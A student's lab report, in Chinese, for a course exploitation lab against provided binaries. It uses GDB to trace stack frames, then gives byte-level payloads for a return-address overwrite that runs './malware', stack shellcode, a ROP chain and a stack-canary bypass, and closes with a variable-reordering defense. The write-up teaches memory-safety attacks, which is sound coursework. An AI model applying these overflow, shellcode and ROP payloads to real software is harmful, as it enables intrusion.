# Lab 3: AttackLab 实验报告

> 姓名：李天呈
> 学号：25803050053
> 实验环境：Ubuntu 24.04，x86-64，GDB 15.1 + GEF，Python 3.12

## 一、观察 `input` 栈帧

在 `attack/` 目录中执行：

```text
gdb ./dark-calc
```

在 GEF 中执行：

```text
gef➤  b input
Breakpoint 1 at 0x40197b
gef➤  r
```

GEF 在 `input` 处停下后，输出中的关键部分如下：

```text
trace
[#0] 0x40197b → input()
[#1] 0x401ad1 → main()

registers
$rsp   : 0x0000721000800fe0
$rbp   : 0x0000721000800fe0
$rip   : 0x000000000040197b → <input+0004> sub rsp, 0x10

stack
0x0000721000800fe0│+0x0000: 0x0000721000800ff0 → 0x00007fffffffd720
0x0000721000800fe8│+0x0008: 0x0000000000401ad1 → <main+000e> mov eax, 0x0
0x0000721000800ff0│+0x0010: 0x00007fffffffd720
0x0000721000800ff8│+0x0018: 0x0000000000401c1f → <__wrap_main+0011> mov rsp, r12
```

此时栈上的关键信息如下：

| 地址 | 内容 | 含义 |
| --- | --- | --- |
| `0x721000800fd0` 到 `0x721000800fdf` | `expression[16]` | `input` 的局部字符数组 |
| `0x721000800fe0` | `0x0000721000800ff0` | `main` 的栈帧基址 |
| `0x721000800fe8` | `0x0000000000401ad1` | `input` 的返回地址 |
| `0x721000800ff0` | `0x00007fffffffd720` | `main` 保存的外层 `rbp` |

### 1. `input` 是谁调用的？

GEF 的 `trace` 部分显示：

```text
[#0] 0x40197b → input()
[#1] 0x401ad1 → main()
```

因此 `input` 由 `main` 调用。

### 2. `input` 的前三条指令

GEF 的 `code:x86:64` 部分显示：

```text
0x401977 <input+0000> push rbp
0x401978 <input+0001> mov  rbp,rsp
0x40197b <input+0004> sub  rsp,0x10
0x40197f <input+0008> mov  esi,0xf
```

这三条指令是函数序言（prologue）：

1. `push rbp` 把调用者 `main` 的 `rbp` 压栈，以便函数返回时恢复。
2. `mov rbp,rsp` 把当前栈顶作为 `input` 的栈帧基址。
3. `sub rsp,0x10` 把栈顶向下移动 16 字节，为 `expression[16]` 分配空间。

因此 `$rbp` 指向的内存值来自 `main` 的原 `rbp`，由 `push rbp` 写入。

### 3. `$rbp + 8` 处存的值

这是 `main` 中调用 `input` 后的下一条指令地址。

`main` 的相关汇编代码为：

```asm
401ac3: push rbp
401ac4: mov  rbp,rsp
401ac7: mov  eax,0x0
401acc: call 0x401977 <input>
401ad1: mov  eax,0x0
401ad6: call 0x4019d7 <eval>
```

`call` 在跳转到 `input` 前会把返回地址压栈。在这里，压入的是 `0x401ad1`。

故 `$rbp+8` 处的值是：

```text
0x0000000000401ad1
```


### 4. `call` 写入返回地址的过程

在 GEF 中执行 `b *0x401acc`、`r`，再用 `si` 从 `call input` 前逐条执行，结果如下：

| 停下的位置 | RIP | RBP | RSP | 栈顶内容 |
| --- | --- | --- | --- | --- |
| `call input` 执行前 | `0x401acc` | `0x721000800ff0` | `0x721000800ff0` | `0x00007fffffffd720` |
| `call` 执行后 | `0x401977` | `0x721000800ff0` | `0x721000800fe8` | `0x0000000000401ad1` |
| `push rbp` 执行后 | `0x401978` | `0x721000800ff0` | `0x721000800fe0` | `0x0000721000800ff0` |
| `mov rbp,rsp` 执行后 | `0x40197b` | `0x721000800fe0` | `0x721000800fe0` | `0x0000721000800ff0` |
| `sub rsp,0x10` 执行后 | `0x40197f` | `0x721000800fe0` | `0x721000800fd0` | `0x0000000000000000` |

因此，是 `main` 中位于 `0x401acc` 的：

```asm
call 0x401977 <input>
```

把下一条指令地址 `0x401ad1` 压入栈。之后 `input` 的 `push rbp` 保存调用者基址，`mov rbp,rsp` 建立新栈帧，`sub rsp,0x10` 分配局部变量空间。

### 5. `call`、prologue、`leave` 和 `ret` 的作用

从 `input` 的 `leave` 之前继续使用 GEF 单步执行，结果如下：

| 执行位置 | RIP | RBP | RSP | 返回地址位置 |
| --- | --- | --- | --- | --- |
| `leave` 执行前 | `0x4019d5` | `0x721000800fe0` | `0x721000800fd0` | `[rbp+8] = 0x401ad1` |
| `leave` 执行后，到达 `ret` | `0x4019d6` | `0x721000800ff0` | `0x721000800fe8` | `[rsp] = 0x401ad1` |
| `ret` 执行后 | `0x401ad1` | `0x721000800ff0` | `0x721000800ff0` | 返回到 `main+14` |

由此可得：

- `call`：把返回地址 `0x401ad1` 压入栈并跳转到 `input`。
- prologue：`push rbp` 保存调用者基址，`mov rbp,rsp` 建立新栈帧，`sub rsp,0x10` 分配 16 字节局部空间。
- `leave`：先令 `rsp=rbp`，再执行 `pop rbp`，所以 RBP 从 `0x721000800fe0` 恢复到 `0x721000800ff0`，RSP 指向返回地址。
- `ret`：从 RSP 处弹出 `0x401ad1` 写入 RIP，RSP 继续增加 8，控制返回到 `main+14`。

## 二、用不同长度的输入测试 `dark-calc`

### 20 个字符

输入 20 个 `A` 时：

```text
Enter an expression (length up to 15):
Executing: echo $((AAAAAAAAAAAAAAA))
```

`gets()` 写入了 20 个字符和一个 NUL，因此：

- 前 16 字节覆盖 `expression`。
- 接下来的 4 字节覆盖保存的 `rbp` 的低 32 位。
- 返回地址仍然是原来的 `0x401ad1`。

`eval()` 又把表达式长度限制为 15，所以命令行中只出现 15 个 `A`。之后读取到 EOF，程序进入空输入分支并退出，因此这次没有立即崩溃。

在 `gets()` 返回后，用 GDB 查看栈：

```text
0x721000800fd0: 4141414141414141  4141414141414141
0x721000800fe0: 0000720041414141  0000000000401ad1
0x721000800ff0: 00007fffffffd720  0000000000401c1f
```

### 32 个字符

输入 32 个 `B` 时，程序收到 SIGSEGV，退出状态为 139。

在 `gets()` 返回后的栈内容为：

```text
0x721000800fd0: 4242424242424242  4242424242424242
0x721000800fe0: 4242424242424242  4242424242424242
0x721000800ff0: 00007fffffffd700  0000000000401c1f
```

此时：

- 16 字节缓冲区被覆盖。
- 8 字节保存的 `rbp` 被覆盖。
- 8 字节返回地址被改为 `0x4242424242424242`。

执行 `ret` 时，CPU 尝试跳转到该地址，但它不可执行，因此发生段错误。

## 三、利用缓冲区漏洞执行 `./malware`

### 攻击思路

`input()` 返回后，`main()` 原本会调用 `eval()`。我们可以把 `input()` 的返回地址直接改为 `eval()` 中调用 `system()` 之前的位置，使 `command_buf` 中保存的字符串被当作 shell 命令执行。

于是关键代码如下：

```asm
401a6b: mov edi,0x6030d0
401a70: call 0x4017e0 <system@plt>
```

`0x6030d0` 是全局变量 `command_buf` 的地址，只需跳转到 `0x401a6b`。

### Payload 布局

| 相对 `expression` 的偏移 | 长度 | 内容 | 作用 |
| --- | ---: | --- | --- |
| `+0` | 10 | `./malware\x00` | 要执行的命令及字符串终止符 |
| `+10` | 6 | `######` | 填满 16 字节缓冲区 |
| `+16` | 8 | `BBBBBBBB` | 覆盖保存的 `rbp` |
| `+24` | 8 | `6b 1a 40 00 00 00 00 00` | 返回地址 `0x401a6b` |
| `+32` | 1 | `\n` | 结束 `gets()` 输入 |

`input()` 会先执行：

```c
strcpy(command_buf, expression);
```

由于 `./malware` 后面紧接 NUL，复制到全局缓冲区的内容就是干净的 `./malware`。之后 `leave; ret` 读取被覆盖的返回地址，跳转到 `0x401a6b`。

`system()` 返回后，伪造栈帧没有合法退出路径，所以进程最终以 SIGBUS 结束。`dark-calc` 的输出正确，验证通过。

## 四、用 GDB 检查 `main` 的机器码

先执行：

```text
disas main
```

得到：

```text
0x0000000000401ac3 <+0>: push rbp
0x0000000000401ac4 <+1>: mov  rbp,rsp
0x0000000000401ac7 <+4>: mov  eax,0x0
0x0000000000401acc <+9>: call 0x401977 <input>
```

此时我们直接观察到了每条指令的起始地址。`<+0>`、`<+1>`、`<+4>`、`<+9>` 是相对于 `main` 起始地址 `0x401ac3` 的字节偏移，所以还能看出相邻指令之间相差 1、3、5 字节。

接着执行：

```text
x/24bx 0x401ac3
```

得到：

```text
0x401ac3 <main>:   0x55 0x48 0x89 0xe5 0xb8 0x00 0x00 0x00
0x401acb <main+8>: 0x00 0xe8 0xa6 0xfe 0xff 0xff 0xb8 0x00
0x401ad3 <main+16>:0x00 0x00 0x00 0xe8 0xfc 0xfe 0xff 0xff
```

`x/24bx` 直接显示了从 `0x401ac3` 开始的连续 24 个内存字节。结合 `disas main` 的指令信息，前三行指令对应的机器码是：

```text
0x401ac3: 55                push rbp
0x401ac4: 48 89 e5          mov rbp,rsp
0x401ac7: b8 00 00 00 00    mov eax,0x0
```

这些机器码按照地址递增的方式连续排列：

```text
0x401ac3: 55 48 89 e5 b8 00 00 00 00
          |  |        |
          |  |        +-- mov eax,0（5 字节）
          |  +----------- mov rbp,rsp（3 字节）
          +-------------- push rbp（1 字节）
```

为了直接从执行过程确认每条指令的长度，在第一条指令处设置绝对地址断点：

```text
b *0x401ac3
r
```

命中断点后 RIP 为 `0x401ac3`。连续执行三次 `si`，观察到：

| 执行情况 | RIP |
| --- | --- |
| 第一次 `si` 执行完 `push rbp` 后 | `0x401ac4` |
| 第二次 `si` 执行完 `mov rbp,rsp` 后 | `0x401ac7` |
| 第三次 `si` 执行完 `mov eax,0x0` 后 | `0x401acc` |

这验证了 `push rbp`、`mov rbp,rsp`、`mov eax,0x0` 分别占 1、3、5 字节。

最后，根据每条指令的起始地址和 RIP 增量归纳出内存区间：

| 指令 | 起始地址 | 字节数 | GDB 中直接观测到的下一条 RIP | 内存地址区间（闭区间）|
| --- | --- | ---: | --- | --- |
| `push rbp` | `0x401ac3` | 1 | `0x401ac4` | `0x401ac3` 到 `0x401ac3` |
| `mov rbp,rsp` | `0x401ac4` | 3 | `0x401ac7` | `0x401ac4` 到 `0x401ac6` |
| `mov eax,0x0` | `0x401ac7` | 5 | `0x401acc` | `0x401ac7` 到 `0x401acb` |

## 五、栈空间执行

`dark-calc` 为了实现本任务，使用 `init_fixed_stack()` 创建了一个固定地址的栈：

```text
mmap 基址：0x721000000000
映射大小：0x802000
栈顶地址：0x721000801000
```

在 `input` 中：

```text
rbp        = 0x721000800fe0
expression = rbp - 0x10
           = 0x721000800fd0
```

因此可以把 shellcode 放在 `0x721000800fd0`，并把 `input` 的返回地址改成该地址。

那么我们现在的目标是调用：

```c
grade_eval(4)
```

`grade_eval` 的地址为 `0x401a87`。第一个整数参数放在 `edi` 中，于是使用如下 shellcode：

```text
bf 04 00 00 00                   mov edi,0x4
48 b8 87 1a 40 00 00 00 00 00    movabs rax,0x401a87
ff d0                            call rax
```

共 17 字节。后面填充 7 个 NOP，正好填满 24 字节，即 16 字节缓冲区加 8 字节保存的 `rbp`。

### Payload 布局

```text
0x721000800fd0  shellcode（17 字节）+ 7 个 NOP
0x721000800fe8  return address = 0x721000800fd0
```

`input` 返回时，`ret` 把 RIP 设置为 `0x721000800fd0`，CPU 开始执行栈上的 shellcode。本地测试得到了成功攻击结果。

## 六、ROP

`dark-calc-nx` 的栈不可执行，且使用普通用户栈，受 ASLR 影响。不过它还是 non-PIE 程序，所以 `.text` 和 GOT 的地址固定。

### gadget 搜寻

提示中给出的 gadget 范围是：

```text
0x4019d0 到 0x401ae3
```

寻找有用的片段：

```asm
0x401a34:
ret
```

```asm
0x401a2a:
pop rbx
pop rbp
pop r12
pop r13
pop r14
pop r15
ret
```

```asm
0x401a10:
mov  rdx,r15
mov  rsi,r14
mov  edi,r13d
call QWORD PTR [r12+rbx*8]
```

调用完成后，CSU 的收尾代码执行：

```asm
0x401a26:
add rsp,0x8
pop rbx
pop rbp
pop r12
pop r13
pop r14
pop r15
ret
```

### 构造 `grade_eval(4)`

`command_buf` 的地址为：

```text
0x602090
```

payload 的前 8 字节写入 `grade_eval` 的地址。虽然 `strcpy()` 在第一个 NUL 处停止，前三个字节 `78 19 40` 已经写入，而 `command_buf` 在 BSS 中原本为零，因此完整的 64 位值为：

```text
0x0000000000401978
```

第一段 ROP 链设置：

```text
rbx = 0
rbp = 1
r12 = 0x602090
r13 = 4
r14 = 0
r15 = 0
```

随后执行：

```asm
mov edi,r13d
call QWORD PTR [r12+rbx*8]
```

也就是：

```c
grade_eval(4);
```

### 调用 `exit`

`grade_eval` 返回后，`rbx` 增加为 1。把 `rbp` 设为 1，可以让 CSU 收尾代码跳过循环并进入函数尾声。

第二段调用把 `r12` 指向 GOT 中的 `exit` 项：

```text
0x602060
```

并把 `r13` 设为 0，这样最后执行的就是：

```c
exit(0);
```

### 栈对齐

System V ABI 要求函数执行 `call` 后进入被调函数时，`rsp mod 16 = 8`。若直接从 `input` 的返回地址跳到 `0x401a2a`，经过 6 次 `pop` 和一次 `ret` 后，执行 `call [r12]` 前的 `rsp mod 16 = 8`，导致 `grade_eval` 入口的 `rsp mod 16 = 0`，不符合 ABI。

因此 ROP 链最前面先跳到 `0x401a34` 的 `ret` gadget，只消耗一个栈槽并改变 RSP 的 8 字节对齐状态。随后进入 `0x401a2a`、装载寄存器并执行 `call [r12]` 时，`grade_eval` 入口的 `rsp mod 16 = 8`，满足 ABI。这样入口栈指针为：

```text
rsp = 0x00007fffffffd6a8
rdi = 0x4
rip = 0x0000000000401978 <grade_eval>
```

CSU 收尾代码中的 `add rsp,8` 和 6 次 `pop` 就继续保持了第二次调用的对齐状态。


本地实测输出验证通过，进程最后通过 `exit(0)` 正常退出。

## 七、Canary

### 栈布局

`dark-log` 中 `struct log_frame` 的关键布局如下：

| 相对 `rbp` 的偏移 | 大小 | 对象 |
| --- | ---: | --- |
| `rbp-0x120` | 128 | `expression[128]` |
| `rbp-0x0a0` | 128 | `logMsg[128]` |
| `rbp-0x020` | 4 | `len` |
| `rbp-0x018` | 8 | `pad[8]` |
| `rbp-0x008` | 8 | Canary |
| `rbp` | 8 | 保存的 `rbp` |
| `rbp+0x008` | 8 | 返回地址 |

### 绕过思路

如果直接从 `expression` 一直写到返回地址，会同时覆盖 Canary，触发 `__stack_chk_fail()`。

我们考虑利用可控的 `len` 改变第二次 `memcpy` 的目标：

```c
memcpy(logMsg + len, expression, sizeof(expression));
```

第一阶段让 `gets()` 覆盖到 `len`，并把它设置为：

```text
160 = 0xa0
```

输入在第 256 字节后结束，没有触碰 Canary。

第二阶段计算目标地址：

```text
logMsg + len
= (rbp - 0xa0) + 0xa0
= rbp
```

因此 `memcpy` 从保存的 `rbp` 开始写入，而 Canary 位于 `rbp-8`，完全不在写入范围内。

### Payload 结构

前 128 字节被复制到保存的 `rbp` 及其高地址方向：

```text
偏移 0：保存的 rbp 填充值
偏移 8：ret gadget，0x4018a4
偏移 16：pop rdi; ret，0x4018a3
偏移 24：参数 4
偏移 32：grade_eval，0x401677
```

`0x4018a3` 是一个非对齐 gadget：

```text
0x4018a3: 5f c3    pop rdi; ret
```

它最前面的 `ret` 用于调整栈对齐：

```text
input: ret
       -> 0x4018a4: ret
          -> 0x4018a3: pop rdi; ret
             -> 参数 4
                -> grade_eval
```

最终相当于调用：

```c
grade_eval(4);
```

本地测试攻击成功，得到目标输出。

## 八、如何重排局部变量防御

当前结构体由源码固定了成员顺序，因此编译器不能单独调整结构体内部字段的位置。

那我们就把 `len` 移到两个字符数组之前：

```c
struct log_frame {
    int len;
    char expression[128];
    char logMsg[128];
    char pad[8];
};
```

这样一来，栈从低地址向高地址增长时，`expression` 溢出后只会经过 `logMsg` 和 `pad`，无法反向覆盖位于更低地址的 `len`。

这样第二次 `memcpy` 的偏移无法再被攻击者设为 160，目标位置不会移动到保存的 `rbp`，该绕过方式失效。
